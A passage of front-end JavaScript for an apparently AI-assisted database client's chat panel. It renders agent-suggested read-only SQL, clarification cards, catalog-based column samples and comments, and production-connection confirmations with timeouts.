    const log = aiLogEl(host); if (log) log.classList.toggle('busy', !!st._busy);
    const ta = host.querySelector('.db-ai-input'); if (ta) ta.disabled = !!st._busy;
    const send = host.querySelector('.db-ai-send'); if (send) send.textContent = st._busy ? 'Стоп' : (st._editing ? 'Переспросить' : 'Спросить');
  }
  function aiNearBottom(log) { return log.scrollHeight - log.scrollTop - log.clientHeight < 80; }
  function aiRefreshMsg(host, msg, opts = {}) {
    const old = aiMsgNode(host, msg);
    if (!old) { if (!opts.silent) renderAiChat(host); return; }
    destroyChartsIn(old);
    old.replaceWith(aiMakeNode(msg, host));
    aiSyncBusy(host);
  }
  function aiAppendMsg(host, msg) {
    const st = aiSession();
    const log = aiLogEl(host); if (!log) { renderAiChat(host); return; }
    const stick = aiNearBottom(log);
    const welcome = log.querySelector('.db-ai-welcome'); if (welcome) welcome.remove();
    const prev = st.messages[st.messages.indexOf(msg) - 1];
    if (prev) aiRefreshMsg(host, prev, { silent: true });   // бывший последний теряет кнопки «последнего»
    log.appendChild(aiMakeNode(msg, host));
    aiSyncBusy(host);
    if (stick) log.scrollTop = log.scrollHeight;
  }
  // hover-actions strip (top-right of a bubble): copy / regenerate / edit
  function aiCopyBtn(text, title) { const b = iconBtn('db-ai-act', 'copy', title || 'Копировать', 13); b.onclick = (e) => { e.stopPropagation(); lite.copyText(text || ''); toast('Скопировано'); }; return b; }
  function aiMsgActs(...btns) { const w = el('div', 'db-ai-msgacts'); for (const b of btns) if (b) w.appendChild(b); return w; }
  // переиграть ход: срезаем сообщение и всё, что было после него, и спрашиваем модель заново
  function aiRegen(host, msg) {
    const st = aiSession(); if (st._busy) return;
    const i = st.messages.indexOf(msg); if (i < 0) return;
    st.messages.length = i; st._editing = null;
    aiPersist(); renderAiChat(host); aiRun(host);
  }
  // правка своего сообщения: текст уезжает в поле ввода, отправка срезает всё, что было после него
  function aiEditStart(host, msg) {
    const st = aiSession(); if (st._busy) return;
    const i = st.messages.indexOf(msg); if (i < 0) return;
    st._editing = { idx: i, text: msg.text || '' };
    renderAiChat(host);
  }
  function renderAiMsg(msg, host) {
    const st = aiSession();
    const last = st.messages[st.messages.length - 1] === msg;
    if (msg.role === 'user') {
      const w = el('div', 'db-ai-msg user'); const bub = el('div', 'db-ai-bubble');
      bub.appendChild(el('div', 'db-ai-text', msg.text));
      const ed = iconBtn('db-ai-act', 'pencil', 'Изменить и переспросить', 13);
      ed.dataset.idle = '1';   // во время запроса гасится классом .busy, а не пересборкой узла
      ed.onclick = (e) => { e.stopPropagation(); aiEditStart(host, msg); };
      bub.appendChild(aiMsgActs(aiCopyBtn(msg.text, 'Копировать сообщение'), ed));
      w.appendChild(bub); return w;
    }
    if (msg.role === 'result') return aiResultCard(msg, host);
    const w = el('div', 'db-ai-msg asst'); const bub = el('div', 'db-ai-bubble md');
    if (msg.streaming) {
      // поток пишем в отдельный сегмент с markdown-типографикой; по завершении узел пересобирается
      const seg = el('div', 'db-ai-md');
      if (msg.text) mdInto(seg, msg.text); else seg.appendChild(aiTyping());
      bub.appendChild(seg); st._streamEl = seg;
    }
    else {
      const parts = parseAssistant(msg.text || '');
      if (!parts.length) bub.textContent = '(пусто)';
      for (const p of parts) {
        if (p.type === 'md') { if (p.text.trim()) { const seg = el('div', 'db-ai-md'); mdInto(seg, p.text); bub.appendChild(seg); } }
        else if (p.type === 'ask') bub.appendChild(aiAskCard(host, p.ask));
        else if (p.type === 'schema') bub.appendChild(aiSchemaCard(host, p.tables));
        else if (p.type === 'chart') bub.appendChild(aiStandaloneChart(host, p.chart));
        else bub.appendChild(aiSqlCard(host, p.sql, p.chart));
      }
      // план из нескольких запросов: гоняем их подряд, не дёргая модель после каждого
      const steps = parts.filter((p) => p.type === 'sql' && isReadOnlyQuery(p.sql));
      if (steps.length > 1) {
        const wrap = el('div', 'db-ai-multirun');
        const all = el('button', 'btn primary', `Выполнить все по очереди · ${steps.length}`);
        all.dataset.idle = '1';
        all.onclick = () => { all.disabled = true; aiExecuteAll(host, steps.map((p) => ({ sql: p.sql, chart: p.chart }))); };
        wrap.appendChild(all); bub.appendChild(wrap);
      }
      const regen = last ? iconBtn('db-ai-act', 'refresh', 'Переспросить — пересоздать этот ответ', 13) : null;
      if (regen) { regen.dataset.idle = '1'; regen.onclick = (e) => { e.stopPropagation(); aiRegen(host, msg); }; }
      if ((msg.text || '').trim() || regen) bub.appendChild(aiMsgActs((msg.text || '').trim() ? aiCopyBtn(msg.text, 'Копировать ответ ИИ') : null, regen));
    }
    w.appendChild(bub); return w;
  }
  // clarification card — Claude-terminal style: vertical option plaques (custom radio/checkbox),
  // a free-text «свой ответ» field, and a «Отправить» button. Single- or multi-select.
  function aiAskCard(host, ask) {
    const card = el('div', 'db-ai-askcard');
    const bar = el('div', 'db-ai-sqlbar'); bar.append(icon('sparkles', 13), el('span', 'db-ai-sqllabel', 'Нужно уточнение' + (ask.multi ? ' · можно выбрать несколько' : '')));
    card.appendChild(bar);
    if (ask.question) card.appendChild(el('div', 'db-ai-askq', ask.question));
    const opts = el('div', 'db-ai-askopts');
    const sel = new Set();
    const askName = 'dbaiask-' + (++aiSeq);   // unique radio group per card
    const send = el('button', 'btn primary db-ai-asksendbtn', 'Отправить');
    const refresh = () => { send.disabled = !(sel.size || customTa.value.trim()); };
    (ask.options || []).forEach((o) => {
      const row = el('label', 'db-ai-optrow');
      const inp = el('input', 'db-ai-optinput'); inp.type = ask.multi ? 'checkbox' : 'radio'; inp.name = askName;
      const box = el('span', 'db-ai-optbox' + (ask.multi ? '' : ' radio'));
      inp.onchange = () => { if (ask.multi) { inp.checked ? sel.add(o) : sel.delete(o); } else { sel.clear(); if (inp.checked) sel.add(o); } refresh(); };
      row.append(inp, box, el('span', 'db-ai-optlabel', o));
      opts.appendChild(row);
    });
    card.appendChild(opts);
    const customWrap = el('div', 'db-ai-customrow');
    const customTa = el('textarea', 'db-ai-custominput'); customTa.placeholder = 'Свой ответ…'; customTa.rows = 1;
    customTa.oninput = () => { customTa.style.height = 'auto'; customTa.style.height = Math.min(140, customTa.scrollHeight) + 'px'; refresh(); };
    customWrap.appendChild(customTa); card.appendChild(customWrap);
    const submit = () => { const parts = [...sel]; const c = customTa.value.trim(); if (c) parts.push(c); if (!parts.length) return; aiSend(host, parts.join(', ')); };
    customTa.onkeydown = (e) => { if (e.key === 'Enter' && (e.ctrlKey || e.metaKey)) { e.preventDefault(); submit(); } };
    send.onclick = submit;
    const sendRow = el('div', 'db-ai-asksend'); sendRow.appendChild(send); card.appendChild(sendRow);
    refresh();
    return card;
  }
  // «@schema users orders» от агента: сопоставляем имена с реальными ключами схемы
  function aiResolveTables(names) {
    const keys = Object.keys(dbColsCache || {});
    const out = [];
    for (const n of names) {
      const low = String(n).toLowerCase();
      const k = keys.find((x) => x.toLowerCase() === low) || keys.find((x) => aiBareName(x).toLowerCase() === low);
      if (k && !out.includes(k)) out.push(k);
    }
    return out;
  }
  // ── частые значения низкокардинальных колонок: без них агент сочиняет WHERE status = 'Оплачен'
  // там, где в базе лежит 'paid'. Берём готовую статистику СУБД (один запрос на всю базу), а не
  // DISTINCT по каждой колонке. SQLite такой статистики не отдаёт — там просто без примеров.
  const aiExtrasByConn = new Map();   // connId → { samples: {'schema.table.col': ['paid',…]}, comments: {'schema.table[.col]': '…'} }
  const AI_SAMPLE_MAX = 6;
  function parsePgArrayText(s) {
    const out = []; const str = String(s || '');
    const body = str.startsWith('{') ? str.slice(1, -1) : str;
    let cur = '', q = false;
    for (let i = 0; i < body.length; i++) {
      const ch = body[i];
      if (q) { if (ch === '\\') { cur += body[++i] || ''; } else if (ch === '"') q = false; else cur += ch; continue; }
      if (ch === '"') { q = true; continue; }
      if (ch === ',') { out.push(cur); cur = ''; continue; }
      cur += ch;
    }
    if (cur) out.push(cur);
    return out.map((v) => v.trim()).filter(Boolean);
  }
  async function aiLoadSamples(type) {
    const sql = type === 'postgres'
      // только строковые/enum/bool колонки и не *_id: идентификаторы и числа как «примеры» бесполезны
      ? `SELECT s.schemaname || '.' || s.tablename AS t, s.attname AS c, s.most_common_vals::text AS v
         FROM pg_stats s
         JOIN pg_namespace n ON n.nspname = s.schemaname
         JOIN pg_class cl ON cl.relnamespace = n.oid AND cl.relname = s.tablename
         JOIN pg_attribute a ON a.attrelid = cl.oid AND a.attname = s.attname
         JOIN pg_type ty ON ty.oid = a.atttypid
         WHERE s.schemaname NOT IN ('pg_catalog', 'information_schema')
           AND s.most_common_vals IS NOT NULL AND s.n_distinct > 0 AND s.n_distinct <= 50
           AND (ty.typname IN ('text', 'varchar', 'bpchar', 'name', 'bool') OR ty.typtype = 'e')
           AND s.attname !~ '(^|_)id$' LIMIT 2000`
      : type === 'mysql'
        ? `SELECT CONCAT(TABLE_SCHEMA, '.', TABLE_NAME) AS t, COLUMN_NAME AS c, COLUMN_TYPE AS v
           FROM information_schema.COLUMNS WHERE DATA_TYPE IN ('enum', 'set') AND TABLE_SCHEMA = DATABASE() LIMIT 2000`
        : null;
    const map = {};
    if (!sql) return map;
    const r = await lite.db.queryRo(dbActiveId, sql);
    // нет прав на статистику — не ошибка сценария: просто идём без примеров значений
    if (r && !r.error && Array.isArray(r.rows)) {
      for (const row of r.rows) {
        const [t, c, v] = row;
        if (!t || !c || v == null) continue;
        const list = type === 'mysql'
          ? [...String(v).matchAll(/'((?:[^']|'')*)'/g)].map((m) => m[1].replace(/''/g, "'"))
          : parsePgArrayText(v);
        const vals = list.slice(0, AI_SAMPLE_MAX).map((s) => (s.length > 24 ? s.slice(0, 24) + '…' : s));
        if (vals.length) map[t + '.' + c] = vals;
      }
    }
    return map;
  }
  // ── комментарии таблиц и колонок (COMMENT ON / COLUMN COMMENT): самый дешёвый прирост точности,
  // потому что объясняют агенту смысл поля лучше, чем его имя.
  async function aiLoadComments(type) {
    const sql = type === 'postgres'
      ? `SELECT n.nspname || '.' || c.relname AS t, '' AS col, obj_description(c.oid, 'pg_class') AS d
         FROM pg_class c JOIN pg_namespace n ON n.oid = c.relnamespace
         WHERE c.relkind IN ('r', 'v', 'm', 'p') AND n.nspname NOT IN ('pg_catalog', 'information_schema')
           AND obj_description(c.oid, 'pg_class') IS NOT NULL
         UNION ALL
         SELECT n.nspname || '.' || c.relname, a.attname, col_description(c.oid, a.attnum)
         FROM pg_class c JOIN pg_namespace n ON n.oid = c.relnamespace
         JOIN pg_attribute a ON a.attrelid = c.oid AND a.attnum > 0 AND NOT a.attisdropped
         WHERE c.relkind IN ('r', 'v', 'm', 'p') AND n.nspname NOT IN ('pg_catalog', 'information_schema')
           AND col_description(c.oid, a.attnum) IS NOT NULL
         LIMIT 3000`
      : type === 'mysql'
        ? `SELECT CONCAT(TABLE_SCHEMA, '.', TABLE_NAME) AS t, '' AS col, TABLE_COMMENT AS d
           FROM information_schema.TABLES WHERE TABLE_SCHEMA = DATABASE() AND TABLE_COMMENT <> ''
           UNION ALL
           SELECT CONCAT(TABLE_SCHEMA, '.', TABLE_NAME), COLUMN_NAME, COLUMN_COMMENT
           FROM information_schema.COLUMNS WHERE TABLE_SCHEMA = DATABASE() AND COLUMN_COMMENT <> ''
           LIMIT 3000`
        : null;   // SQLite комментариев не хранит
    const map = {};
    if (!sql) return map;
    const r = await lite.db.queryRo(dbActiveId, sql);
    if (r && !r.error && Array.isArray(r.rows)) {
      for (const row of r.rows) {
        const [t, col, d] = row;
        const text = String(d == null ? '' : d).replace(/\s+/g, ' ').trim();
        if (!t || !text) continue;
        map[col ? t + '.' + col : t] = text.length > 160 ? text.slice(0, 160) + '…' : text;
      }
    }
    return map;
  }
  function aiExtras() { return aiExtrasByConn.get(dbActiveId) || { samples: {}, comments: {} }; }
  async function aiLoadExtras() {
    const id = dbActiveId;   // запросы ушли к этой базе — под её id и кладём, даже если уже переключились
    if (aiExtrasByConn.has(id)) return;
    const type = dbActiveConn ? dbActiveConn.type : null;
    const [samples, comments] = await Promise.all([aiLoadSamples(type), aiLoadComments(type)]);
    aiExtrasByConn.set(id, { samples, comments });
  }
  // подтянуть метаданные (типы/PK/FK) для таблиц, которые попадут в промпт подробно;
  // getMeta не кидает, а возвращает {error} — поэтому Promise.all тут безопасен
  async function aiEnsureMeta(st) {
    const keys = Object.keys(dbColsCache || {});
    const want = [...new Set([...(st.pinTables || []), ...aiMentionedTables(st, keys)])].filter((k) => keys.includes(k) && !metaCache.has(k)).slice(0, 12);
    if (!want.length) return;
    await Promise.all(want.map((k) => { const i = k.indexOf('.'); return getMeta(i < 0 ? '' : k.slice(0, i), i < 0 ? k : k.slice(i + 1)); }));
  }
  async function aiPinTables(keys) {
    const st = aiSession();
    st.pinTables = [...new Set([...(st.pinTables || []), ...keys])];
    for (const k of keys) {
      if (metaCache.has(k)) continue;
      const i = k.indexOf('.');
      const r = await getMeta(i < 0 ? '' : k.slice(0, i), i < 0 ? k : k.slice(i + 1));
      if (r && r.error) toast(r.error, { kind: 'err' });
    }
    aiPersist();
  }
  function aiSchemaCard(host, tables) {
    const st = aiSession();
    const card = el('div', 'db-ai-sqlcard');
    const resolved = aiResolveTables(tables);
    const bar = el('div', 'db-ai-sqlbar');
    bar.append(icon('database', 13), el('span', 'db-ai-sqllabel', 'Агент запросил структуру таблиц'));
    card.append(bar, el('div', 'db-ai-schemalist', (resolved.length ? resolved : tables).join(', ')));
    if (!resolved.length) { card.appendChild(el('div', 'db-ai-warn', 'Таких таблиц в базе нет — уточните название в следующем сообщении.')); return card; }
    const missing = resolved.filter((k) => !(st.pinTables || []).includes(k));
    if (!missing.length) { card.appendChild(el('div', 'db-ai-schemaok', 'Структура передана агенту.')); return card; }
    const acts = el('div', 'db-ai-sqlacts');
    const go = el('button', 'btn primary', 'Показать структуру и продолжить');
    go.onclick = async () => { go.disabled = true; await aiPinTables(missing); renderAiChat(host); aiRun(host); };
    acts.appendChild(go); card.appendChild(acts);
    return card;
  }
  // a chart the agent attached without (or after) the SQL → draw it from the latest result in the session
  function aiStandaloneChart(host, chart) {
    const st = aiSession();
    let data = null;
    for (let i = st.messages.length - 1; i >= 0; i--) { const m = st.messages[i]; if (m.role === 'result' && m.columns && m.rows && m.rows.length) { data = m; break; } }
    const wrap = el('div', 'db-ai-chart');
    if (!data) { wrap.appendChild(el('div', 'db-ai-warn', 'Нет данных для графика — сначала выполните запрос.')); return wrap; }
    const spec = resolveChartSpec(data.columns, data.colTypes, chart);
    renderChartCanvas(wrap, spec.type, data.columns, data.rows, spec, { download: true });
    return wrap;
  }
  // «Выполнить с промптом»: инструкция едет вместе с результатом, поэтому вывод агента следует
  // указанию пользователя, а не собственному представлению модели об отчёте.
  const AI_RUN_PRESETS = ['Кратко: 3 главных вывода', 'Только цифры, без воды', 'Найди аномалии и выбросы', 'Построй график по этим данным', 'Сравни с предыдущим периодом'];
  function aiRunNoteBox(onRun) {
    const box = el('div', 'db-ai-runprompt hidden');
    box.appendChild(el('div', 'db-ai-runprompt-h', 'Что учесть в ответе'));
    const ta = el('textarea', 'db-ai-custominput'); ta.rows = 2;
    ta.placeholder = 'Напр.: «выводы списком, отметь, каких данных не хватает» (Ctrl+Enter — выполнить)';
    box.appendChild(ta);
    const chips = el('div', 'db-ai-chips');
    for (const p of AI_RUN_PRESETS) { const c = el('button', 'db-ai-chip', p); c.onclick = () => { const cur = ta.value.trim(); ta.value = cur ? cur.replace(/[;.]\s*$/, '') + '; ' + p : p; ta.focus(); }; chips.appendChild(c); }
    box.appendChild(chips);
    const acts = el('div', 'db-ai-runprompt-acts');
    const go = el('button', 'btn primary', 'Выполнить с промптом');
    const cancel = el('button', 'btn', 'Отмена');
    acts.append(cancel, go); box.appendChild(acts);
    const hide = () => box.classList.add('hidden');
    go.onclick = () => { const v = ta.value.trim(); hide(); onRun(v); };
    cancel.onclick = hide;
    ta.onkeydown = (e) => {
      if (e.key === 'Enter' && (e.ctrlKey || e.metaKey)) { e.preventDefault(); go.onclick(); return; }
      if (e.key === 'Escape') { e.preventDefault(); hide(); }
    };
    return { element: box, toggle: () => { box.classList.toggle('hidden'); if (!box.classList.contains('hidden')) ta.focus(); } };
  }
  // ── предохранители выполнения: время запроса ограничиваем всегда, а на PRODUCTION ещё и
  // спрашиваем подтверждение и предлагаем LIMIT — тяжёлое чтение на боевой базе тоже инцидент.
  const AI_TIMEOUT_MS = 30000, AI_PROD_TIMEOUT_MS = 15000, AI_PROD_LIMIT = 1000;
  const sqlStripped = stripSqlLiterals;   // без комментариев и литералов — общий разбор lib/sqlro.js
  function sqlHasLimit(sql) { return /\blimit\b|\bfetch\s+first\b|\btop\s+\d/i.test(sqlStripped(sql)); }
  function sqlIsSingleSelect(sql) {
    const t = sqlStripped(sql).replace(/;\s*$/, '');
    return /^\s*\(*\s*(select|with)\b/i.test(t) && !t.includes(';');
  }
  // conn — подключение, на котором запрос ВЫПОЛНИТСЯ («-- @db» может увести его с активного)
  function aiProdConfirm(sql, conn = dbActiveConn) {
    return new Promise((resolve) => {
      if (!(conn && conn.isProd)) { resolve(sql); return; }
      let done = false;
      const finish = (v) => { if (!done) { done = true; resolve(v); } };
      const { m, close } = makeModal('<h2>PRODUCTION</h2>', () => finish(null));
      m.classList.add('db-modal');
      m.appendChild(el('div', 'db-prov-sub', `Подключение «${conn.name}» помечено как PRODUCTION. Запрос только читает, но нагрузку на боевую базу всё равно создаёт.`));
      const pre = el('pre', 'db-ai-sql'); pre.textContent = sql; m.appendChild(pre);
      const canLimit = sqlIsSingleSelect(sql) && !sqlHasLimit(sql);
      let addLimit = canLimit;
      if (canLimit) {
        const cb = el('input'); cb.type = 'checkbox'; cb.checked = true;
        cb.onchange = () => { addLimit = cb.checked; };
        const lbl = el('label', 'db-check'); lbl.append(cb, document.createTextNode(` Добавить LIMIT ${AI_PROD_LIMIT}`));
        m.appendChild(lbl);
      }
      const acts = el('div', 'gm-actions'); acts.style.marginTop = '12px';
      const cancel = el('button', 'btn', 'Отмена'); cancel.onclick = () => { finish(null); close(); };
      const go = el('button', 'btn primary', 'Выполнить');
      go.onclick = () => { finish(addLimit ? String(sql).replace(/;\s*$/, '') + `\nLIMIT ${AI_PROD_LIMIT}` : sql); close(); };
      acts.append(cancel, go); m.appendChild(acts);
    });
  }
  // «-- @db <имя>» первой строкой = запрос адресован другой подключённой базе
  function aiSqlTargetConn(st, sql) {
    const m = String(sql).match(/^\s*--\s*@db\s+(.+)$/im);
    if (!m) return dbActiveId;
    const want = m[1].trim().toLowerCase().replace(/^[«"']|[»"']$/g, '');
    const hit = aiExtraConns(st).find((id) => aiConnName(id).toLowerCase() === want);
    return hit || dbActiveId;
  }
  function aiSqlCard(host, sql, chart) {
    const st = aiSession();
    const card = el('div', 'db-ai-sqlcard');
    const ro = isReadOnlyQuery(sql);
    const bar = el('div', 'db-ai-sqlbar'); bar.append(icon('terminal', 13), el('span', 'db-ai-sqllabel', ro ? 'Предложенный запрос (чтение)' : 'Запрос отклонён: не только чтение'));
    const extras = aiExtraConns(st);
    let target = aiSqlTargetConn(st, sql);
    if (extras.length) {
      const sp = el('span'); sp.style.flex = '1'; bar.appendChild(sp);
      const sel = el('select', 'db-ai-agent'); sel.title = 'На какой базе выполнить';
      for (const id of [dbActiveId, ...extras]) { const o = document.createElement('option'); o.value = id; o.textContent = aiConnName(id); if (id === target) o.selected = true; sel.appendChild(o); }
      sel.onchange = () => { target = sel.value; };
      bar.appendChild(sel);
    }
    const pre = el('pre', 'db-ai-sql'); pre.textContent = sql;
    const acts = el('div', 'db-ai-sqlacts');
    const go = (opts) => aiExecute(host, sql, chart, { ...opts, connId: target });
    const run = el('button', 'btn primary', 'Выполнить'); run.disabled = !ro; run.onclick = () => go({});
    const noteBox = aiRunNoteBox((note) => go({ note }));
    const withNote = el('button', 'btn', 'С промптом…'); withNote.disabled = !ro; withNote.title = 'Выполнить и задать инструкцию к ответу агента';
    withNote.onclick = () => noteBox.toggle();
    const runQuiet = iconBtn('drow-act', 'play', 'Выполнить без вывода агента', 13); runQuiet.disabled = !ro; runQuiet.onclick = () => go({ report: false });
    const edit = el('button', 'btn', 'Изменить'); edit.onclick = () => showPrompt('Правка запроса', 'SQL (только чтение):', sql, (v) => { if (v && v.trim()) aiExecute(host, v.trim(), chart, { connId: target }); });
    const fav = iconBtn('drow-act', 'star', 'В избранные запросы', 13); fav.onclick = () => saveQueryAs(sql);
    const copy = iconBtn('drow-act', 'copy', 'Копировать', 13); copy.onclick = () => { lite.copyText(sql); toast('Скопировано'); };
    const toCon = iconBtn('drow-act', 'arrow-right', 'Открыть в SQL-консоли', 13); toCon.onclick = () => { openSqlTab(sql); if (setWsViewFn) setWsViewFn('desk'); };
    acts.append(run, withNote, edit, runQuiet, fav, copy, toCon);
    card.append(bar, pre, acts, noteBox.element);
    if (!ro) card.appendChild(el('div', 'db-ai-warn', 'Этот инструмент выполняет только читающие запросы.'));
    return card;
  }
  // подстановка :параметров — тот же путь, что в SQL-консоли (отмена = запрос не выполняем)
  const aiWithParams = (sqlText) => new Promise((resolve) => runWithParams(sqlText, resolve, () => resolve(null)));
  async function aiExecute(host, sqlIn, chart, opts = {}) {
    if (!isReadOnlyQuery(sqlIn)) { toast('Разрешены только читающие запросы (SELECT/WITH/EXPLAIN)', { kind: 'err' }); return; }
    // На какой базе выполнить: карточка передаёт выбор, «Выполнить все» — нет, поэтому по умолчанию
    // та же разводка «-- @db», что и в карточке (раньше план целиком шёл на активную базу).
    // Подтверждение PRODUCTION — по ЭТОЙ базе, а не по активной: боевая соседняя шла без вопроса.
    const connId = opts.connId || aiSqlTargetConn(aiSession(), sqlIn);
    // активное — из dbActiveConn: его обновляет сохранение профиля, а список подключений тут не перечитывается
    const conn = (connId === dbActiveId ? dbActiveConn : dbConnsList.find((c) => c.id === connId)) || dbActiveConn;
    const withParams = await aiWithParams(sqlIn);
    if (!withParams) return;
    const sql = await aiProdConfirm(withParams, conn);
    if (!sql) return;   // на PRODUCTION пользователь отказался
    const st = aiSession();
    const chatConn = dbActiveId;   // чей это диалог (запрос может идти на другую базу — connId)
    const isProd = !!(conn && conn.isProd);
    const onOtherDb = connId !== dbActiveId;
    const resMsg = { role: 'result', sql, chart, note: opts.note || '', connId, connName: onOtherDb ? aiConnName(connId) : '', pending: true };
    st.messages.push(resMsg); aiAppendMsg(host, resMsg);
    const r = await lite.db.queryRo(connId, sql, { timeoutMs: isProd ? AI_PROD_TIMEOUT_MS : AI_TIMEOUT_MS });
    resMsg.pending = false;
    if (r && r.error) resMsg.error = r.error; else if (r) { resMsg.columns = r.columns; resMsg.colTypes = r.colTypes; resMsg.rows = r.rows; }
    // строки базы с флагом «не отправлять данные» не уходят наружу, даже если она не активная
    resMsg.summary = (onOtherDb ? `База: ${aiConnName(connId)}\n` : '') + aiResultSummary(sql, r || {}, conn);
    aiPersist(chatConn); aiRefreshMsg(host, resMsg);
    // пока шёл запрос, открыли другую базу — не зовём агента с её схемой к чужому диалогу
    if (dbActiveId !== chatConn) return;
    // feed the result back so the agent writes a conclusion / next step (unless the user turned it off)
    if (opts.report != null ? opts.report : aiAutoReport()) aiRun(host);
  }
  async function aiExecuteAll(host, items) {
    const st = aiSession(); if (st._runningAll) return;
    st._runningAll = true;
    try { for (const it of items) await aiExecute(host, it.sql, it.chart, { report: false }); }
    catch (e) { toast('Шаг плана не выполнен: ' + (e && e.message ? e.message : e), { kind: 'err' }); }
    finally { st._runningAll = false; }
    if (aiAutoReport()) aiRun(host);
  }
  function aiResultCard(msg, host) {
    const st = aiSession();
    const card = el('div', 'db-ai-resultcard');
    const bar = el('div', 'db-ai-resultbar');
    bar.append(icon('database', 13), el('span', 'db-ai-resultlabel', (msg.connName ? `[${msg.connName}] ` : '') + (msg.pending ? 'Выполняется…' : (msg.error ? 'Ошибка' : `Результат · строк: ${(msg.rows || []).length}`))));
    const sp = el('span'); sp.style.flex = '1'; bar.appendChild(sp);
    // «Выполняется…» без стоп-крана — это подвисшая карточка; отмену умеет сама СУБД (db:cancel)
    if (msg.pending) {
      const stop = iconBtn('drow-act danger', 'stop', 'Отменить запрос', 13);
      stop.onclick = async () => {
        stop.disabled = true;
        const r = await lite.db.cancel(msg.connId || dbActiveId);
        if (!r || !r.ok) { stop.disabled = false; toast((r && r.error) || 'Не удалось отменить запрос', { kind: 'err' }); }
      };
      bar.appendChild(stop);
    }
    // no conclusion followed (auto-report off or executed silently) → let the user ask for one
    if (!msg.pending && st.messages[st.messages.length - 1] === msg) {
      if (msg.error) {
        const fix = iconBtn('drow-act', 'wrench', 'Попросить исправить запрос', 13); fix.dataset.idle = '1';
        fix.onclick = () => aiSend(host, 'Запрос упал с ошибкой (см. выше). Объясни причину и дай исправленный SQL.');
        bar.appendChild(fix);
      }
      const ask = iconBtn('drow-act', 'sparkles', msg.error ? 'Отправить ошибку агенту' : 'Попросить вывод агента', 13);
      ask.dataset.idle = '1'; ask.onclick = () => aiRun(host); bar.appendChild(ask);
    }
    if (!msg.pending && !msg.error && msg.columns) {
      const exp = iconBtn('drow-act', 'download', 'Экспорт / копирование', 13); exp.onclick = () => openExportModal({ columns: msg.columns, rows: msg.rows }, 'ai_query'); bar.appendChild(exp);
      if (msg.rows && msg.rows.length) { const chartBtn = iconBtn('drow-act', 'graph', 'График', 13); chartBtn.onclick = () => openChart(msg.columns, msg.colTypes, msg.rows); bar.appendChild(chartBtn); }
    }
    card.appendChild(bar);
    if (msg.note) { const n = el('div', 'db-ai-resultnote'); n.append(icon('sparkles', 12), el('span', null, msg.note)); card.appendChild(n); }
    const sqlDet = el('details', 'db-ai-resultsql'); sqlDet.append(el('summary', null, 'SQL'), (() => { const p = el('pre', 'db-ai-sql'); p.textContent = msg.sql; return p; })()); card.appendChild(sqlDet);
    if (msg.pending) { card.appendChild(el('div', 'git-loading', 'Запрос выполняется…')); return card; }
    if (msg.error) { card.appendChild(el('div', 'docker-err', msg.error)); return card; }
    if (!msg.columns) { card.appendChild(el('div', 'db-ai-warn', 'Результат не сохранён — выполните запрос снова.')); return card; }
    if (msg.rowsTrunc) card.appendChild(el('div', 'db-ai-warn', 'Показаны первые 200 строк (полный результат не сохраняется).'));
    if (aiDataWithheld(aiConnById(msg.connId))) card.appendChild(el('div', 'db-ai-warn', 'Данные показаны только здесь: во внешнюю модель отправлены лишь имена колонок и число строк.'));
    // chart (if the agent attached one) + collapsed table below — best-effort, never silently dropped
    let drewChart = false;
    if (msg.chart && msg.columns && msg.rows && msg.rows.length) {
      const spec = resolveChartSpec(msg.columns, msg.colTypes, msg.chart);
      const area = el('div', 'db-ai-chart'); card.appendChild(area); renderChartCanvas(area, spec.type, msg.columns, msg.rows, spec, { download: true }); drewChart = true;
    }
    const gridWrap = el('div', 'db-ai-grid'); card.appendChild(gridWrap);
    const grid = makeGrid({ columns: msg.columns, colTypes: msg.colTypes, rows: msg.rows, onCellMenu: (e, val, colName, _rv, _ri, selInfo) => cellMenu(e, val, colName, null, null, msg.columns, null, null, { columns: msg.columns, rows: msg.rows }, selInfo) });
    gridWrap.appendChild(grid.element);
    if (drewChart) gridWrap.classList.add('collapsed');
    return card;
  }
  function aiSend(host, text) {
    const st = aiSession();
    // правка: срезаем хвост диалога (idx мог устареть, если сообщения уже срезали переспросом)
    const wasEditing = !!st._editing;
    if (st._editing) { st.messages.length = Math.min(st._editing.idx, st.messages.length); st._editing = null; }
    if (!st.messages.some((m) => m.role === 'user')) st.title = text.slice(0, 40);
    st._schemaAuto = 0;   // новый вопрос — снова разрешаем авто-подстановку структуры
    st.ts = Date.now();
    const msg = { role: 'user', text };
    st.messages.push(msg);
    aiPersist();
    if (wasEditing) renderAiChat(host); else aiAppendMsg(host, msg);   // после правки хвост срезан — нужен полный рендер
    aiRun(host);
  }
  // агент попросил структуру → подставляем её сами, но не больше двух раз подряд:
  // дальше решает пользователь кнопкой в карточке, иначе цикл «прошу — не то — прошу снова»
  async function aiMaybeAutoSchema(host, msg, chatConn = dbActiveId, st = aiSession()) {
    if (!st || st._busy || dbActiveId !== chatConn) return;
    const req = parseAssistant(msg.text || '').find((p) => p.type === 'schema');
    if (!req) { st._schemaAuto = 0; return; }
    if ((st._schemaAuto || 0) >= 2) return;
    const fresh = aiResolveTables(req.tables).filter((k) => !(st.pinTables || []).includes(k));
    if (!fresh.length) return;
    st._schemaAuto = (st._schemaAuto || 0) + 1;
    await aiPinTables(fresh);
    if (dbActiveId !== chatConn || aiSession() !== st) return;
    renderAiChat(host); aiRun(host);
  }
  async function aiRun(host) {
    const data = aiData(); const st = aiSession(); if (st._busy) return; st._busy = true;
    const chatConn = dbActiveId;   // поток может закончиться, когда активна уже другая база
    let canceled = false;
    let offData, offDone, offErr, offUsage, asst = null;
    const isVisible = () => dbActiveId === chatConn && aiChats.get(chatConn) && aiChats.get(chatConn).activeId === st.id;
    const cleanup = () => {
      offData && offData(); offDone && offDone(); offErr && offErr(); offUsage && offUsage();
      offData = offDone = offErr = offUsage = null;
      st._busy = false; st._reqId = null; st._streamEl = null; st._cancel = null;
    };
    st._cancel = () => {
      canceled = true;
      const rid = st._reqId;
      cleanup();
      if (rid) { try { lite.dbai.abort(rid); } catch (_) {} }
      if (asst) {
        asst.streaming = false;
        if (!asst.text.trim()) {
          const idx = st.messages.indexOf(asst);
          if (idx >= 0) st.messages.splice(idx, 1);
        }
      }
      aiPersist(chatConn);
      if (isVisible()) { if (asst && st.messages.includes(asst)) aiRefreshMsg(host, asst); else renderAiChat(host); }
    };
    aiSyncBusy(host);
    // подготовка контекста до отправки; сорвалась — снимаем «занят», иначе поле ввода осталось бы заблокированным
    try {
      if (!dbColsCache) { const cr = await lite.db.columns(chatConn); if (dbActiveId === chatConn && cr && !cr.error) dbColsCache = cr.columns || {}; }
      if (canceled || dbActiveId !== chatConn) { cleanup(); return; }
